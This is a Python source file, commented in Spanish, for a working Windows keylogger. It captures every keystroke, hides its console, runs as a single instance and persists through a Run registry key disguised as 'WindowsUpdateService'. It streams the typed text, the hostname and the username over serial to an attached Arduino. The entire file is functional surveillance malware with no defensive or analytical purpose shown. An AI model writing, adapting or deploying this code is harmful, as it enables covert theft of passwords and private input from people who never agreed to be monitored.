import serial
import serial.tools.list_ports
import time
import socket
import getpass
import win32api
import sys
import os
import win32event
import win32con
import winreg
from datetime import datetime

class StealthKeylogger:
    def __init__(self):
        self.arduino = None
        self.running = True
        self.buffer = ""  # Buffer para acumular caracteres
        self.last_key_time = 0
        self.buffer_timeout = 0.1  # Tiempo máximo entre teclas (segundos)
        self.max_buffer_size = 50  # Máximo de caracteres en buffer
        self.setup_stealth()
        
    def setup_stealth(self):
        """Configuración completa de stealth"""
        self.hide_console()
        self.ensure_single_instance()
        
    def hide_console(self):
        """Oculta completamente la consola"""
        try:
            import win32console
            import win32gui
            window = win32console.GetConsoleWindow()
            win32gui.ShowWindow(window, 0)
        except:
            # Si falla, ejecutar sin consola
            if not hasattr(sys, 'frozen'):
                self.rerun_without_console()
    
    def rerun_without_console(self):
        """Re-ejecuta sin consola"""
        try:
            from subprocess import Popen, CREATE_NO_WINDOW
            Popen([sys.executable, __file__], 
                  creationflags=CREATE_NO_WINDOW,
                  stdin=None, stdout=None, stderr=None)
            sys.exit(0)
        except:
            pass
    
    def ensure_single_instance(self):
        """Asegura que solo haya una instancia ejecutándose"""
        try:
            self.mutex = win32event.CreateMutex(None, False, "Global\\KeyloggerStealthMutex123")
            if win32api.GetLastError() == win32con.ERROR_ALREADY_EXISTS:
                sys.exit(0)
        except:
            pass
    
    def install_persistence(self):
        """Instala persistencia en el sistema"""
        try:
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE) as key:
                exe_path = os.path.abspath(__file__)
                winreg.SetValueEx(key, "WindowsUpdateService", 0, winreg.REG_SZ, f'pythonw "{exe_path}"')
            print("Persistencia instalada en registro")
            return True
        except Exception as e:
            print(f"Error instalando persistencia: {e}")
            return False
    
    def detect_arduino(self):
        """Detecta Arduino de forma silenciosa"""
        max_attempts = 5
        for attempt in range(max_attempts):
            try:
                ports = serial.tools.list_ports.comports()
                for port in ports:
                    desc = port.description.upper()
                    if any(name in desc for name in ["ARDUINO", "CH340", "USB-SERIAL", "USB2.0-SERIAL"]):
                        print(f"Arduino detectado en: {port.device}")
                        return port.device
                print(f"Intento {attempt + 1}: Arduino no detectado")
                time.sleep(2)
            except Exception as e:
                print(f"Error detectando Arduino: {e}")
                time.sleep(2)
        return None
    
    def initialize_arduino(self):
        """Inicializa conexión con Arduino"""
        try:
            port = self.detect_arduino()
            if not port:
                return None
                
            self.arduino = serial.Serial(port, 9600, timeout=0)
            time.sleep(2)  # Esperar inicialización
            
            # Enviar información del sistema
            hostname = socket.gethostname()
            username = getpass.getuser()
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            header = f"\n[SYS]{hostname}|{username}|{timestamp}[START]\n"
            self.arduino.write(header.encode())
            
            print("Arduino inicializado correctamente")
            return self.arduino
        except Exception as e:
            print(f"Error inicializando Arduino: {e}")
            return None

    # Configuración de teclas
    SPECIAL_KEYS = {
        0x08: "<BK>", 0x0D: "<EN>", 0x09: "<TAB>", 0x20: " ",
        0x25: "<LEFT>", 0x26: "<UP>", 0x27: "<RIGHT>", 0x28: "<DOWN>",
        0x1B: "<ESC>", 0x2E: "<DEL>", 0x23: "<END>", 0x24: "<HOME>",
    }
    
    ASCII_KEYS = {
        **{code: chr(code) for code in range(0x30, 0x39+1)},  # Números 0-9
        **{code: chr(code) for code in range(0x41, 0x5A+1)},  # Letras A-Z
        0xBA: ";", 0xBB: "=", 0xBC: ",", 0xBD: "-", 0xBE: ".",
        0xBF: "/", 0xC0: "`", 0xDB: "[", 0xDC: "\\", 0xDD: "]",
        0xDE: "'",
    }
    
    SHIFT_SYMBOLS = {
        "1": "!", "2": "@", "3": "#", "4": "$", "5": "%",
        "6": "^", "7": "&", "8": "*", "9": "(", "0": ")",
        "`": "~", "-": "_", "=": "+", "[": "{", "]": "}",
        "\\": "|", ";": ":", "'": "\"", ",": "<", ".": ">",
        "/": "?",
    }
    
    def is_shift_active(self):
        return win32api.GetKeyState(0x10) < 0
    
    def is_caps_active(self):
        return (win32api.GetKeyState(0x14) & 1) != 0
    
    def is_ctrl_active(self):
        return win32api.GetKeyState(0x11) < 0
    
    def is_alt_active(self):
        return win32api.GetKeyState(0x12) < 0
    
    def is_key_pressed(self, vk_code):
        return win32api.GetAsyncKeyState(vk_code) & 0x8000
    
    def should_exit(self):
        """Combinación de salida: CTRL + SHIFT + ALT + X"""
        return (self.is_ctrl_active() and self.is_shift_active() and 
                self.is_alt_active() and self.is_key_pressed(0x58))  # Tecla X
    
    def flush_buffer(self):
        """Envía el buffer actual y lo limpia"""
        if self.buffer:
            self.send_to_arduino(self.buffer)
            self.buffer = ""
    
    def add_to_buffer(self, data):
        """Añade datos al buffer y los envía si es necesario"""
        current_time = time.time()
        
        # Si ha pasado mucho tiempo desde la última tecla, enviar buffer
        if current_time - self.last_key_time > self.buffer_timeout and self.buffer:
            self.flush_buffer()
        
        # Añadir al buffer
        self.buffer += data
        self.last_key_time = current_time
        
        # Si el buffer está lleno, enviarlo
        if len(self.buffer) >= self.max_buffer_size:
            self.flush_buffer()
    
    def send_to_arduino(self, data):
        """Envía datos a Arduino con manejo de errores"""
        try:
            if self.arduino and self.arduino.is_open:
                self.arduino.write(data.encode())
                return True
        except Exception as e:
            print(f"Error enviando datos: {e}")
            try:
                if self.arduino:
                    self.arduino.close()
                self.initialize_arduino()
            except:
                pass
        return False
    
    def process_keystroke(self, vk_code):
        """Procesa una pulsación de tecla"""
        if vk_code in self.SPECIAL_KEYS:
            # Para teclas especiales, enviar buffer primero y luego la tecla especial
            self.flush_buffer()
            special_key = self.SPECIAL_KEYS[vk_code]
            
            if special_key == "<EN>":  # Enter
                self.send_to_arduino("\n")
            elif special_key == "<BK>":  # Backspace
                self.send_to_arduino("[BK]")
            elif special_key == "<TAB>":  # Tab
                self.send_to_arduino("[TAB]")
            else:
                self.send_to_arduino(f"[{special_key[1:-1]}]")  # [LEFT], [RIGHT], etc.
            
        elif vk_code in self.ASCII_KEYS:
            char = self.ASCII_KEYS[vk_code]
            
            if "A" <= char <= "Z":
                if self.is_shift_active() ^ self.is_caps_active():
                    self.add_to_buffer(char)
                else:
                    self.add_to_buffer(char.lower())
                    
            elif char in "0123456789" or char in "`-=[]\\;',./":
                if self.is_shift_active() and char in self.SHIFT_SYMBOLS:
                    self.add_to_buffer(self.SHIFT_SYMBOLS[char])
                else:
                    self.add_to_buffer(char)
                    
            else:
                self.add_to_buffer(char)
    
    def run(self):
        """Bucle principal del keylogger"""
        print("Iniciando sistema stealth...")
        
        # Instalar persistencia
        self.install_persistence()
        
        # Esperar por Arduino
        print("Buscando Arduino...")
        while not self.initialize_arduino() and self.running:
            time.sleep(5)
            if self.should_exit():
                print("Salida solicitada por usuario")
                self.cleanup()
                return
        
        print("Arduino detectado. Iniciando captura...")
        print("Presiona CTRL+SHIFT+ALT+X para detener")
        
        # Bucle de captura
        previous_state = {}
        last_heartbeat = time.time()
        last_buffer_flush = time.time()
        
        while self.running:
            try:
                # Verificar salida
                if self.should_exit():
                    print("Combinación de salida detectada")
                    break
                
                # Heartbeat cada 30 segundos
                if time.time() - last_heartbeat > 30:
                    self.flush_buffer()  # Enviar buffer antes del heartbeat
                    self.send_to_arduino("<HB>")
                    last_heartbeat = time.time()
                
                # Flushear buffer periódicamente (por si acaso)
                if time.time() - last_buffer_flush > 1.0 and self.buffer:
                    self.flush_buffer()
                    last_buffer_flush = time.time()
                
                # Procesar teclas
                for vk_code in range(0x08, 0xFF):
                    pressed = self.is_key_pressed(vk_code)
                    was_pressed = previous_state.get(vk_code, False)
                    
                    if pressed and not was_pressed:
                        self.process_keystroke(vk_code)
                    
                    previous_state[vk_code] = pressed
                
                time.sleep(0.001)  # Pequeña pausa
                    
            except KeyboardInterrupt:
                break
            except Exception as e:
                print(f"Error en bucle principal: {e}")
                continue
        
        # Enviar buffer final antes de salir
        self.flush_buffer()
        self.cleanup()
    
    def cleanup(self):
        """Limpieza antes de salir"""
        print("Limpiando y cerrando...")
        try:
            if self.arduino and self.arduino.is_open:
                self.arduino.write(b"[STOP]")
                time.sleep(0.1)
                self.arduino.close()
                print("Arduino cerrado")
        except:
            pass

def main():
    # Verificar dependencias
    try:
        import serial
        import win32api
    except ImportError as e:
        print(f"Error: Dependencia faltante - {e}")
        print("Ejecuta: pip install pyserial pywin32")
        input("Presiona Enter para salir...")
        return
    
    # Ejecutar keylogger
    keylogger = StealthKeylogger()
    keylogger.run()

if __name__ == "__main__":
    main()